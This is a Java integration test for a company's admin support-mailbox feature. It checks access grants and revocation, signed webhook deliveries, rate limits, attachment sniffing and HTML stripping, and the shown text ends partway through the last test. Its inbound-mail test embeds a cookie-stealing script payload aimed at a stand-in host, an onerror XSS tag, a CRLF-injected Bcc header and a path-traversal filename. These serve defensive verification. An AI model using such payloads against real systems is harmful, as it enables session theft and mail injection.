package com.waka.identity.admin;

import com.waka.identity.api.SupportMailController;
import com.waka.identity.email.EmailSender;
import com.waka.identity.email.PasswordHasher;
import com.waka.identity.files.PrivateFileStore;
import com.waka.identity.files.SupportMailFiles;
import com.waka.identity.otp.OtpCrypto;
import com.waka.identity.otp.PersistedOtpProofVerifier;
import com.waka.identity.profile.ProfileCrypto;
import com.waka.identity.session.EmailAccounts;
import com.waka.identity.session.PersistentSessionService;
import com.waka.identity.session.SessionCrypto;
import com.waka.identity.session.SessionGrant;
import com.waka.identity.session.SessionPolicy;
import com.waka.operations.api.ApiExceptionHandler;
import com.waka.operations.api.RequestDiagnosticsFilter;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.SecureRandom;
import java.time.Clock;
import java.time.Duration;
import java.time.Instant;
import java.time.LocalDateTime;
import java.time.ZoneId;
import java.time.ZoneOffset;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HexFormat;
import java.util.List;
import java.util.Map;
import java.util.UUID;
import java.util.concurrent.atomic.AtomicReference;
import java.util.regex.Pattern;
import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.condition.EnabledIfEnvironmentVariable;
import org.junit.jupiter.api.io.TempDir;
import org.springframework.beans.factory.support.DefaultListableBeanFactory;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.jdbc.datasource.DataSourceTransactionManager;
import org.springframework.jdbc.datasource.DriverManagerDataSource;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import org.springframework.test.web.servlet.RequestBuilder;
import org.springframework.test.web.servlet.request.MockHttpServletRequestBuilder;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;
import org.springframework.transaction.support.TransactionTemplate;
import tools.jackson.databind.JsonNode;
import tools.jackson.databind.json.JsonMapper;
import tools.jackson.databind.node.ObjectNode;

import static com.waka.identity.admin.StaffPost.Level.CHEF;
import static com.waka.identity.admin.StaffPost.Level.MEMBRE;
import static org.junit.jupiter.api.Assertions.*;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;

/**
 * Founder, 13 December 2026: the members he or the chief of the customer service allows read and answer the e-mails of
 * assistance@ouimoon.com from the administration. Checked on MySQL: who may give the access (and nobody further), its
 * immediate withdrawal, the conversations of nobody else (IDOR), the signed deliveries of the Worker (forged, stale,
 * replayed), the limits, the attachments recognised by their first bytes, the texts never shown as HTML, the headers
 * nobody can add, a single e-mail per click, and the journal naming who sent what.
 */
@EnabledIfEnvironmentVariable(named = "WAKA_VERIFY_MYSQL", matches = "true")
class SupportMailboxMySqlVerificationTest {
    private record Person(char[] token, UUID account) { }
    private record Staff(Person person, byte[] secret, char[] adminToken) { }
    private static final Pattern CODE = Pattern.compile("(?m)^([0-9]{6})$");
    private static final String FOUNDER = "fondateur.ouimoon@gmail.com", PAUL = "paul.etoa@gmail.com", AMINA = "amina.nkoulou@yahoo.fr";
    private static final String CHRISTIAN = "christian.ndzana@gmail.com", BRUNO = "bruno.mbarga@gmail.com";
    private static final String HERVE = "herve.manga@gmail.com", HERVE_WORK = "h.manga@sotrac-cameroun.cm";
    private static final char[] PASSWORD = "Soleil de Kribi 7".toCharArray();
    private static final AdminPolicy POLICY = new AdminPolicy(Duration.ofMinutes(30), Duration.ofHours(2), 5,
            Duration.ofMinutes(2), Duration.ofMinutes(5));
    private static final String BASE = "/api/v1/admin/support-mail", INBOUND = "/api/v1/support-mail/inbound";
    private static final String ADMIN_HEADER = "X-Waka-Admin-Session";
    /** A shared secret drawn for this run only, never written anywhere. */
    private static final String SECRET = drawSecret();
    private static String drawSecret() {
        byte[] bytes = new byte[32];
        new java.security.SecureRandom().nextBytes(bytes);
        return java.util.Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
    }
    private static final byte[] PNG = { (byte) 0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 13, 'I', 'H', 'D', 'R' };
    private static final byte[] JPEG = { (byte) 0xFF, (byte) 0xD8, (byte) 0xFF, (byte) 0xE0, 0, 16, 'J', 'F', 'I', 'F' };
    private static final JsonMapper JSON = new JsonMapper();
    private final String client = UUID.randomUUID().toString();
    @TempDir Path folder;
    private JdbcTemplate jdbc;
    private DataSourceTransactionManager manager;
    private MutableClock clock;
    private Mailbox mailbox;
    private Outbox outbox;
    private EmailAccounts emails;
    private PersistentAdminService admin;
    private AdminTeam team;
    private SupportMailbox support;
    private ProfileCrypto mailCrypto;
    private SupportMailFiles files;
    private byte[][] keys;
    private String gate;
    private SecureRandom random;

    @BeforeEach void prepare() throws IOException {
        String url = required("WAKA_DB_URL");
        if (!url.startsWith("jdbc:mysql://127.0.0.1:3306/waka_test?")
                || !url.contains("sslMode=VERIFY_CA") || url.contains("user=") || url.contains("password=")) {
            throw new IllegalStateException("LOCAL_TEST_DATABASE_REQUIRED");
        }
        var source = new DriverManagerDataSource(url, required("WAKA_DB_USER"), required("WAKA_DB_PASSWORD"));
        jdbc = new JdbcTemplate(source); jdbc.setQueryTimeout(10);
        manager = new DataSourceTransactionManager(source);
        random = new SecureRandom();
        keys = new byte[11][32];
        for (byte[] key : keys) random.nextBytes(key);
        clock = new MutableClock(); mailbox = new Mailbox(); outbox = new Outbox();
        var sessions = new PersistentSessionService(jdbc, manager, new PersistedOtpProofVerifier(jdbc, new OtpCrypto(keys[0], keys[1], random), clock),
                new SessionCrypto(keys[2], random), new SessionPolicy(Duration.ofHours(24), Duration.ofHours(2)), clock);
        gate = sessions.identityGateHash();
        emails = new EmailAccounts(sessions, new ProfileCrypto(keys[3], keys[4], "email-local", random),
                new PasswordHasher(1_000, random), mailbox, EmailAccounts.Policy.standard(), random);
        admin = new PersistentAdminService(sessions, jdbc, manager, new AdminCrypto(keys[5], keys[6], "cle-locale", random), POLICY, clock, FOUNDER);
        team = new AdminTeam(admin, mailbox);
        mailCrypto = new ProfileCrypto(keys[7], keys[8], "assistance-locale", random);
        files = new SupportMailFiles(new PrivateFileStore(Files.createDirectories(folder.resolve("assistance")), keys[9], keys[10], "local-1", random));
        support = mailbox(outbox, SECRET);
    }

    private SupportMailbox mailbox(EmailSender sender, String secret) {
        return new SupportMailbox(admin, team, new TransactionTemplate(manager), mailCrypto, files, sender,
                secret == null ? null : secret.getBytes(StandardCharsets.US_ASCII), clock, random);
    }

    @AfterEach void cleanOnlyOurRandomNamespace() {
        try {
            if (jdbc != null && gate != null) {
                List<String> refs = new ArrayList<>(jdbc.queryForList("SELECT id FROM identity_account WHERE gate_hash=?", String.class, gate));
                refs.addAll(jdbc.queryForList("SELECT id FROM admin_invitation WHERE gate_hash=?", String.class, gate));
                refs.addAll(jdbc.queryForList("SELECT id FROM admin_grant WHERE gate_hash=?", String.class, gate));
                refs.addAll(jdbc.queryForList("SELECT id FROM support_mail_thread WHERE gate_hash=?", String.class, gate));
                refs.addAll(jdbc.queryForList("SELECT id FROM support_mail_message WHERE gate_hash=?", String.class, gate));
                refs.addAll(jdbc.queryForList("SELECT id FROM support_mail_attachment WHERE gate_hash=?", String.class, gate));
                refs.addAll(jdbc.queryForList("SELECT signature_mac FROM support_mail_delivery WHERE gate_hash=?", String.class, gate));
                for (String ref : refs) jdbc.update("DELETE FROM audit_event WHERE object_ref=? OR actor_ref=?", ref, ref);
                for (String table : List.of("support_mail_attachment", "support_mail_message", "support_mail_thread", "support_mail_delivery",
                        "admin_staff_post", "admin_invitation", "admin_session", "admin_totp", "admin_grant",
                        "identity_email_code", "identity_password_failure", "identity_session_recovery", "identity_session",
                        "filing_city", "connection_city", "connection_city_day", "identity_account", "identity_google_token_use", "identity_session_gate")) {
                    jdbc.update("DELETE FROM " + table + " WHERE gate_hash=?", gate);
                }
            }
        } finally {
            if (keys != null) for (byte[] key : keys) Arrays.fill(key, (byte) 0);
        }
    }

    @Test void theFounderAndTheChiefGiveTheMailboxAndNobodyFurther() throws Exception {
        Staff founder = staff(signUp(FOUNDER));
        team.invite(founder.person.token, client, founder.adminToken, PAUL, StaffPost.SERVICE_CLIENT, CHEF);
        team.invite(founder.person.token, client, founder.adminToken, AMINA, StaffPost.SERVICE_CLIENT, MEMBRE);
        team.invite(founder.person.token, client, founder.adminToken, CHRISTIAN, StaffPost.SERVICE_CLIENT, MEMBRE);
        team.invite(founder.person.token, client, founder.adminToken, BRUNO, StaffPost.MARKETING, MEMBRE);
        Staff paul = staff(signUp(PAUL)), amina = staff(signUp(AMINA)), christian = staff(signUp(CHRISTIAN)), bruno = staff(signUp(BRUNO));
        MockMvc mvc = mvc();

        // No post carries it: the chief of the customer service has nothing yet, nor may he give it.
        expect(mvc, as(paul, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, as(paul, get(BASE + "/access")), 403, "POST_NOT_ALLOWED");
        expect(mvc, give(paul, amina.person.account), 403, "POST_NOT_ALLOWED");
        expect(mvc, get(BASE + "/access"), 401, null, "no session");
        expect(mvc, get(BASE + "/threads").header("Authorization", "Bearer " + new String(amina.person.token))
                .header("X-Waka-Client-Instance", client), 401, null, "no administrative session");

        // The founder holds it (super administrator) and sees the whole team.
        JsonNode list = json(expect(mvc, as(founder, get(BASE + "/access")), 200, null));
        assertTrue(list.get("superAdmin").asBoolean());
        assertEquals(4, list.get("members").size());
        for (JsonNode member : list.get("members")) assertTrue(member.get("mayChange").asBoolean());
        String paulGrant = json(expect(mvc, give(founder, paul.person.account), 200, null)).get("grantId").asString();

        // The chief now sees his service's members only, and gives to them only.
        JsonNode chiefList = json(expect(mvc, as(paul, get(BASE + "/access")), 200, null));
        assertFalse(chiefList.get("superAdmin").asBoolean());
        List<String> seen = new ArrayList<>();
        for (JsonNode member : chiefList.get("members")) seen.add(member.get("accountId").asString());
        assertEquals(List.of(amina.person.account.toString(), christian.person.account.toString()).stream().sorted().toList(),
                seen.stream().sorted().toList());
        String aminaGrant = json(expect(mvc, give(paul, amina.person.account), 200, null)).get("grantId").asString();
        expect(mvc, give(paul, bruno.person.account), 403, "POST_NOT_ALLOWED");
        expect(mvc, give(paul, paul.person.account), 403, "POST_NOT_ALLOWED");
        assertEquals("SUPPORT_MAIL_CHEF", jdbc.queryForObject("SELECT reason_code FROM admin_grant WHERE gate_hash=? AND id=?", String.class, gate, aminaGrant));
        assertEquals(1, audits("SUPPORT_MAIL_ACCESS_GIVEN", paul.person.account.toString(), aminaGrant));
        assertTrue(deniedCount(paul.person.account) >= 1, "a refused grant stays in the journal");

        // Amina reads the mailbox, but cannot hand it on.
        expect(mvc, as(amina, get(BASE + "/threads")), 200, null);
        expect(mvc, give(amina, christian.person.account), 403, "POST_NOT_ALLOWED");
        expect(mvc, as(amina, get(BASE + "/access")), 403, "POST_NOT_ALLOWED");
        expect(mvc, as(bruno, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");

        // What the founder gave, the chief cannot take back; what he gave himself, he can, and it ends at once.
        String christianGrant = json(expect(mvc, give(founder, christian.person.account), 200, null)).get("grantId").asString();
        expect(mvc, revoke(paul, christianGrant), 403, "POST_NOT_ALLOWED");
        expect(mvc, revoke(paul, aminaGrant), 204, null);
        expect(mvc, as(amina, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        assertEquals(1, audits("SUPPORT_MAIL_ACCESS_WITHDRAWN", paul.person.account.toString(), aminaGrant));

        // The founder takes back anything: the chief's own access, then what the chief gave.
        String again = json(expect(mvc, give(paul, amina.person.account), 200, null)).get("grantId").asString();
        expect(mvc, revoke(founder, paulGrant), 204, null);
        expect(mvc, as(paul, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, give(paul, christian.person.account), 403, "POST_NOT_ALLOWED");
        expect(mvc, revoke(founder, again), 204, null);
        expect(mvc, as(amina, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        // Nobody withdraws their own, nor the super administrator's.
        String founderGrant = jdbc.queryForObject("SELECT id FROM admin_grant WHERE gate_hash=? AND account_id=? AND admin_function='SUPPORT_MAIL' "
                + "AND revoked_at IS NULL", String.class, gate, founder.person.account.toString());
        expect(mvc, revoke(founder, founderGrant), 403, "POST_NOT_ALLOWED");
        expect(mvc, revoke(founder, UUID.randomUUID().toString()), 404, "RESOURCE_NOT_FOUND");

        // Leaving the customer service ends what its chief gave; what the founder gave stays.
        expect(mvc, give(founder, paul.person.account), 200, null);
        expect(mvc, give(paul, amina.person.account), 200, null);
        team.changePost(founder.person.token, client, founder.adminToken, amina.person.account, StaffPost.MARKETING, MEMBRE);
        team.changePost(founder.person.token, client, founder.adminToken, christian.person.account, StaffPost.MARKETING, MEMBRE);
        expect(mvc, as(amina, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, as(christian, get(BASE + "/threads")), 200, null);

        // Review of 13 December 2026: what a chief gave ends with his own access, by whichever page it is taken back...
        team.changePost(founder.person.token, client, founder.adminToken, amina.person.account, StaffPost.SERVICE_CLIENT, MEMBRE);
        String paulNow = activeGrant(paul.person.account);
        String cascaded = json(expect(mvc, give(paul, amina.person.account), 200, null)).get("grantId").asString();
        expect(mvc, revoke(founder, paulNow), 204, null);
        expect(mvc, as(amina, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        assertEquals("GRANTOR_LOST_ACCESS", jdbc.queryForObject("SELECT revoke_reason FROM admin_grant WHERE gate_hash=? AND id=?", String.class, gate, cascaded));
        assertEquals(1, audits("SUPPORT_MAIL_ACCESS_WITHDRAWN", founder.person.account.toString(), cascaded));
        expect(mvc, give(founder, paul.person.account), 200, null);
        expect(mvc, give(paul, amina.person.account), 200, null);
        admin.revoke(founder.person.token, client, founder.adminToken, UUID.fromString(activeGrant(paul.person.account)), "FIN_DE_MISSION");
        expect(mvc, as(amina, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        // ... when he leaves the chief's post (what the founder gave him stays) ...
        expect(mvc, give(founder, paul.person.account), 200, null);
        expect(mvc, give(paul, amina.person.account), 200, null);
        team.changePost(founder.person.token, client, founder.adminToken, paul.person.account, StaffPost.SERVICE_CLIENT, MEMBRE);
        expect(mvc, as(amina, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, as(paul, get(BASE + "/threads")), 200, null);
        // ... and when he leaves the team.
        team.changePost(founder.person.token, client, founder.adminToken, paul.person.account, StaffPost.SERVICE_CLIENT, CHEF);
        expect(mvc, give(paul, amina.person.account), 200, null);
        team.remove(founder.person.token, client, founder.adminToken, paul.person.account);
        expect(mvc, as(amina, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
    }

    /** K119: a break ends only when somebody who may resumes the member, never by lending them the mailbox. */
    @Test void theMailboxNeverOpensTheAdministrationToSomebodyOnABreak() throws Exception {
        Staff founder = staff(signUp(FOUNDER));
        team.invite(founder.person.token, client, founder.adminToken, PAUL, StaffPost.SERVICE_CLIENT, CHEF);
        team.invite(founder.person.token, client, founder.adminToken, AMINA, StaffPost.SERVICE_CLIENT, MEMBRE);
        team.invite(founder.person.token, client, founder.adminToken, CHRISTIAN, StaffPost.SERVICE_CLIENT, MEMBRE);
        Staff paul = staff(signUp(PAUL)), amina = staff(signUp(AMINA)), christian = staff(signUp(CHRISTIAN));
        MockMvc mvc = mvc();
        expect(mvc, give(founder, paul.person.account), 200, null);
        expect(mvc, give(paul, christian.person.account), 200, null);

        // The founder puts Amina on a break: neither her chief nor the founder gives her the mailbox meanwhile.
        team.pause(founder.person.token, client, founder.adminToken, amina.person.account, true);
        expect(mvc, give(paul, amina.person.account), 409, "MEMBER_PAUSED");
        expect(mvc, give(founder, amina.person.account), 409, "MEMBER_PAUSED");
        assertEquals(0, jdbc.queryForObject("SELECT COUNT(*) FROM admin_grant WHERE gate_hash=? AND account_id=? AND revoked_at IS NULL", Integer.class,
                gate, amina.person.account.toString()));
        for (JsonNode member : json(expect(mvc, as(paul, get(BASE + "/access")), 200, null)).get("members")) {
            boolean onBreak = member.get("accountId").asString().equals(amina.person.account.toString());
            assertEquals(onBreak, member.has("pausedAt"), "the break is shown, and only then");
            assertEquals(!onBreak, member.get("mayChange").asBoolean(), "nothing to give on a break");
        }

        // Whatever line stands for her, even one the server wrote, opens nothing until she is resumed.
        String line = UUID.randomUUID().toString();
        new TransactionTemplate(new DataSourceTransactionManager(jdbc.getDataSource())).executeWithoutResult(status ->
                admin.insertGrant(line, amina.person.account.toString(), AdminFunction.SUPPORT_MAIL, paul.person.account.toString(), "SUPPORT_MAIL_CHEF", clock.instant()));
        clock.advance(31);
        assertEquals(AdminException.Code.ACCESS_PAUSED, assertThrows(AdminException.class,
                () -> admin.open(amina.person.token, client, current(amina.secret))).code());
        assertEquals(AdminException.Code.ACCESS_PAUSED, assertThrows(AdminException.class, () -> admin.enroll(amina.person.token, client)).code());
        expect(mvc, as(amina, get(BASE + "/threads")), 401, null, "her session ended with the break");
        // That line can still be taken back, and is shown as held.
        for (JsonNode member : json(expect(mvc, as(founder, get(BASE + "/access")), 200, null)).get("members")) {
            if (member.get("accountId").asString().equals(amina.person.account.toString())) assertTrue(member.get("mayChange").asBoolean());
        }
        expect(mvc, revoke(founder, line), 204, null);
        team.pause(founder.person.token, client, founder.adminToken, amina.person.account, false);
        expect(mvc, give(paul, amina.person.account), 200, null);

        // A chief on a break no longer stands behind those he lent it to; resumed, he has his own back and lends again.
        team.pause(founder.person.token, client, founder.adminToken, paul.person.account, true);
        expect(mvc, as(christian, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
        team.pause(founder.person.token, client, founder.adminToken, paul.person.account, false);
        assertNotNull(activeGrant(paul.person.account));
        expect(mvc, as(christian, get(BASE + "/threads")), 403, "ACTION_NOT_ALLOWED");
    }

    private String activeGrant(UUID account) {
        return jdbc.queryForObject("SELECT id FROM admin_grant WHERE gate_hash=? AND account_id=? AND admin_function='SUPPORT_MAIL' AND revoked_at IS NULL",
                String.class, gate, account.toString());
    }

    @Test void theWorkerMustSignEachDeliveryAndOnlyTextIsKept() throws Exception {
        Staff founder = staff(signUp(FOUNDER));
        MockMvc mvc = mvc();
        ObjectNode message = message(HERVE, "Bonjour\r\nBcc: espion@exemple.com", "<msg-1@mail.gmail.com>", null);
        message.putNull("text");
        message.put("html", "<html><head><style>p{}</style></head><body><p>Mon chauffeur n’est pas venu.</p>"
                + "<script>fetch('https://exemple.com/'+document.cookie)</script><img src=x onerror=alert(1)><br>Merci &amp; bonne journée</body></html>");
        var parts = message.putArray("attachments");
        parts.addObject().put("filename", "recu.png").put("content", Base64.getEncoder().encodeToString(PNG));
        parts.addObject().put("filename", "facture.pdf").put("content", Base64.getEncoder().encodeToString(
                "<html><script>alert(1)</script></html>".getBytes(StandardCharsets.UTF_8)));
        parts.addObject().put("filename", "programme.exe").put("content", Base64.getEncoder().encodeToString(new byte[] { 'M', 'Z', 0, 0 }));
        parts.addObject().put("filename", "../../etc/photo\r\n.exe").put("content", Base64.getEncoder().encodeToString(JPEG));
        byte[] body = JSON.writeValueAsBytes(message);
        long now = clock.instant().getEpochSecond();

        // Unsigned, badly signed, signed with another secret, too old, from the future: refused, nothing kept.
        expect(mvc, post(INBOUND).contentType("application/json").content(body), 400, null, "no signature");
        expect(mvc, signed(body, now, "0".repeat(64)), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, signed(body, now, sign(body, now, "Autre-secret-qui-ne-convient-pas-du-tout-123")), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, signed(body, now - 600, sign(body, now - 600, SECRET)), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, signed(body, now + 600, sign(body, now + 600, SECRET)), 403, "ACTION_NOT_ALLOWED");
        byte[] tampered = Arrays.copyOf(body, body.length);
        tampered[tampered.length - 3] ^= 1;
        expect(mvc, signed(tampered, now, sign(body, now, SECRET)), 403, "ACTION_NOT_ALLOWED");
        assertEquals(0, count("support_mail_message"));

        // Signed: kept once. The same request again is a replay; the same message under a new signature is not kept twice.
        String signature = sign(body, now, SECRET);
        assertEquals("stored", json(expect(mvc, signed(body, now, signature), 200, null)).get("outcome").asString());
        expect(mvc, signed(body, now, signature), 403, "ACTION_NOT_ALLOWED");
        clock.advance(2);
        assertEquals("duplicate", json(expect(mvc, signed(body, now + 2, sign(body, now + 2, SECRET)), 200, null)).get("outcome").asString());
        assertEquals(1, count("support_mail_message"));

        // Read back: one subject line, the text without any script or tag, two attachments kept by their first bytes.
        JsonNode thread = json(expect(mvc, as(founder, get(BASE + "/threads")), 200, null)).get("threads").get(0);
        assertEquals(HERVE, thread.get("correspondent").asString());
        assertEquals("Bonjour Bcc: espion@exemple.com", thread.get("subject").asString());
        JsonNode conversation = json(expect(mvc, as(founder, get(BASE + "/threads/" + thread.get("id").asString())), 200, null));
        JsonNode received = conversation.get("messages").get(0);
        String text = received.get("text").asString();
        assertTrue(text.contains("Mon chauffeur n’est pas venu."), text);
        assertTrue(text.contains("Merci & bonne journée"), text);
        for (String forbidden : List.of("<", "script", "cookie", "onerror", "style")) assertFalse(text.contains(forbidden), text);
        assertEquals(2, received.get("refusedAttachments").asInt());
        JsonNode kept = received.get("attachments");
        assertEquals(2, kept.size());
        assertEquals("image/png", kept.get(0).get("type").asString());
        assertEquals("recu.png", kept.get(0).get("name").asString());
        assertEquals("image/jpeg", kept.get(1).get("type").asString());
        assertFalse(kept.get(1).get("name").asString().contains("/"));
        assertFalse(kept.get(1).get("name").asString().contains("\n"));
        // Nothing in clear in the database.
        for (byte[] cipher : jdbc.queryForList("SELECT body_cipher FROM support_mail_message WHERE gate_hash=?", byte[].class, gate)) {
            assertFalse(new String(cipher, StandardCharsets.ISO_8859_1).contains("chauffeur"));
        }
        for (byte[] cipher : jdbc.queryForList("SELECT correspondent_cipher FROM support_mail_thread WHERE gate_hash=?", byte[].class, gate)) {
            assertFalse(new String(cipher, StandardCharsets.ISO_8859_1).contains("manga"));
        }
        assertEquals(1, jdbc.queryForObject("SELECT COUNT(*) FROM audit_event WHERE event_type='SUPPORT_MAIL_READ' AND actor_ref=?", Integer.class,
                founder.person.account.toString()));

        // An attachment is downloaded as itself, never opened as a page; nobody else gets it.
        String png = kept.get(0).get("id").asString();
        MvcResult file = expect(mvc, as(founder, get(BASE + "/attachments/" + png)), 200, null);
        assertArrayEquals(PNG, file.getResponse().getContentAsByteArray());
        assertEquals("image/png", file.getResponse().getContentType());
        assertEquals("nosniff", file.getResponse().getHeader("X-Content-Type-Options"));
        assertTrue(file.getResponse().getHeader("Content-Disposition").startsWith("attachment;"));
        assertTrue(file.getResponse().getHeader("Content-Security-Policy").contains("sandbox"));
        expect(mvc, get(BASE + "/attachments/" + png), 401, null, "no session");
        expect(mvc, as(founder, get(BASE + "/attachments/" + UUID.randomUUID())), 404, "RESOURCE_NOT_FOUND");
        expect(mvc, as(founder, get(BASE + "/attachments/x")), 400, null, "not an identifier");

        // Strict input: an unknown field, a body too large, without the secret installed.
        ObjectNode odd = message(HERVE, "Question", "<msg-2@mail.gmail.com>", "Bonjour");
        odd.put("admin", true);
        byte[] oddBody = JSON.writeValueAsBytes(odd);
        expect(mvc, signed(oddBody, now + 2, sign(oddBody, now + 2, SECRET)), 400, "INVALID_REQUEST");
        byte[] huge = new byte[SupportMailbox.MAX_INBOUND_BYTES + 10];
        Arrays.fill(huge, (byte) ' ');
        expect(mvc, signed(huge, now + 2, sign(huge, now + 2, SECRET)), 413, null, "too large");
        MockMvc closed = mvc(mailbox(outbox, null));
        byte[] fresh = JSON.writeValueAsBytes(message(HERVE, "Question", "<msg-3@mail.gmail.com>", "Bonjour"));
        expect(closed, signed(fresh, now + 2, sign(fresh, now + 2, SECRET)), 503, null, "no secret installed");

        // A message from the mailbox itself is ignored (no loop); one sender is limited to 20 an hour.
        byte[] own = JSON.writeValueAsBytes(message(SupportMailbox.MAILBOX, "Copie", "<msg-4@ouimoon.com>", "Boucle"));
        assertEquals("ignored", json(expect(mvc, signed(own, now + 2, sign(own, now + 2, SECRET)), 200, null)).get("outcome").asString());
        int stored = 0, limited = 0;
        for (int i = 0; i < 22; i++) {
            byte[] flood = JSON.writeValueAsBytes(message("annonces.massives@exemple.com", "Offre " + i, "<flood-" + i + "@exemple.com>", "Achetez"));
            String outcome = json(expect(mvc, signed(flood, now + 2, sign(flood, now + 2, SECRET)), 200, null)).get("outcome").asString();
            if (outcome.equals("stored")) stored++; else if (outcome.equals("limited")) limited++;
        }
        assertEquals(SupportMailbox.SENDER_HOURLY, stored);
        assertEquals(2, limited);
    }

    @Test void membersAnswerOnceWithinTheirLimitsToTheAddressOfTheConversation() throws Exception {
        Staff founder = staff(signUp(FOUNDER));
        team.invite(founder.person.token, client, founder.adminToken, AMINA, StaffPost.SERVICE_CLIENT, MEMBRE);
        team.invite(founder.person.token, client, founder.adminToken, BRUNO, StaffPost.MARKETING, MEMBRE);
        Staff amina = staff(signUp(AMINA)), bruno = staff(signUp(BRUNO));
        MockMvc mvc = mvc();
        String aminaGrant = json(expect(mvc, give(founder, amina.person.account), 200, null)).get("grantId").asString();
        long now = clock.instant().getEpochSecond();
        ObjectNode first = message(HERVE, "Remboursement de ma course", "<CAF1234@mail.gmail.com>", "Bonjour, ma course de mardi a été payée deux fois.");
        // Review of 13 December 2026: a Reply-To would make Ouimoon write to a third person; it is shown, never used.
        first.put("replyTo", "victime.tierce@exemple.com");
        byte[] firstBody = JSON.writeValueAsBytes(first);
        expect(mvc, signed(firstBody, now, sign(firstBody, now, SECRET)), 200, null);
        clock.advance(5);
        JsonNode thread = json(expect(mvc, as(amina, get(BASE + "/threads")), 200, null)).get("threads").get(0);
        String threadId = thread.get("id").asString(), reference = thread.get("reference").asString();
        assertEquals(HERVE, thread.get("correspondent").asString(), "the answer goes to the sender, never to the Reply-To");
        String firstText = json(expect(mvc, as(amina, get(BASE + "/threads/" + thread.get("id").asString())), 200, null))
                .get("messages").get(0).get("text").asString();
        assertTrue(firstText.startsWith("[L’expéditeur demande une réponse à victime.tierce@exemple.com."), firstText);

        // The same Message-ID from someone else is a message of its own, never hidden as a copy.
        ObjectNode same = message(HERVE_WORK, "Remboursement de ma course", "<CAF1234@mail.gmail.com>", "Je confirme pour Hervé.");
        byte[] sameBody = JSON.writeValueAsBytes(same);
        assertEquals("stored", json(expect(mvc, signed(sameBody, now, sign(sameBody, now, SECRET)), 200, null)).get("outcome").asString());
        // Nor is a reminder sent again without a Message-ID.
        ObjectNode reminder = message(HERVE_WORK, "Relance", null, "Toujours rien reçu.");
        byte[] reminderBody = JSON.writeValueAsBytes(reminder);
        expect(mvc, signed(reminderBody, now, sign(reminderBody, now, SECRET)), 200, null);
        clock.advance(1);
        assertEquals("stored", json(expect(mvc, signed(reminderBody, now + 1, sign(reminderBody, now + 1, SECRET)), 200, null))
                .get("outcome").asString());
        // A message signed as coming from Ouimoon's own domain is not kept (no loop, no internal relay).
        byte[] internal = JSON.writeValueAsBytes(message("paul@ouimoon.com", "Interne", "<i1@ouimoon.com>", "Bonjour"));
        assertEquals("ignored", json(expect(mvc, signed(internal, now + 1, sign(internal, now + 1, SECRET)), 200, null)).get("outcome").asString());
        assertFalse(json(expect(mvc, as(amina, get(BASE + "/threads")), 200, null)).get("canManageAccess").asBoolean());

        // Nobody else's conversation: unknown identifiers, no access, no session.
        expect(mvc, as(amina, get(BASE + "/threads/" + UUID.randomUUID())), 404, "RESOURCE_NOT_FOUND");
        expect(mvc, answer(amina, UUID.randomUUID().toString(), UUID.randomUUID(), "Bonjour"), 404, "RESOURCE_NOT_FOUND");
        expect(mvc, as(bruno, get(BASE + "/threads/" + threadId)), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, answer(bruno, threadId, UUID.randomUUID(), "Bonjour"), 403, "ACTION_NOT_ALLOWED");
        expect(mvc, get(BASE + "/threads/" + threadId), 401, null, "no session");

        // Amina answers; a second click sends nothing more; the same key with another text is refused.
        UUID key = UUID.randomUUID();
        String words = "Bonjour Hervé, le second paiement vous sera remboursé sous 48 heures.";
        JsonNode sent = json(expect(mvc, answer(amina, threadId, key, words), 200, null));
        assertEquals("sent", sent.get("state").asString());
        assertFalse(sent.get("replay").asBoolean());
        assertEquals(1, outbox.sent.size());
        EmailSender.Message out = outbox.sent.getLast();
        assertEquals(HERVE, out.to());
        assertEquals("Re: Remboursement de ma course [#" + reference + "]", out.subject());
        assertEquals("<CAF1234@mail.gmail.com>", out.headers().get("In-Reply-To"));
        assertTrue(out.text().startsWith(words));
        assertTrue(out.text().contains("#" + reference));
        assertTrue(json(expect(mvc, answer(amina, threadId, key, words), 200, null)).get("replay").asBoolean());
        assertEquals(1, outbox.sent.size());
        expect(mvc, answer(amina, threadId, key, words + " Cordialement."), 409, "IDEMPOTENCY_KEY_REUSED");
        String messageId = sent.get("messageId").asString();
        assertEquals(1, audits("SUPPORT_MAIL_SENT", amina.person.account.toString(), messageId));
        JsonNode shown = json(expect(mvc, as(founder, get(BASE + "/threads/" + threadId)), 200, null)).get("messages");
        assertEquals(AMINA, shown.get(1).get("sentBy").asString(), "the conversation names who answered");

        // Hervé answers, quoting our message: it joins the conversation. From another address with the reference: a new one.
        ObjectNode back = message(HERVE, "Re: Remboursement de ma course [#" + reference + "]", "<CAF5678@mail.gmail.com>", "Merci beaucoup.");
        back.put("inReplyTo", outbox.lastId);
        byte[] backBody = JSON.writeValueAsBytes(back);
        clock.advance(5);
        expect(mvc, signed(backBody, now, sign(backBody, now, SECRET)), 200, null);
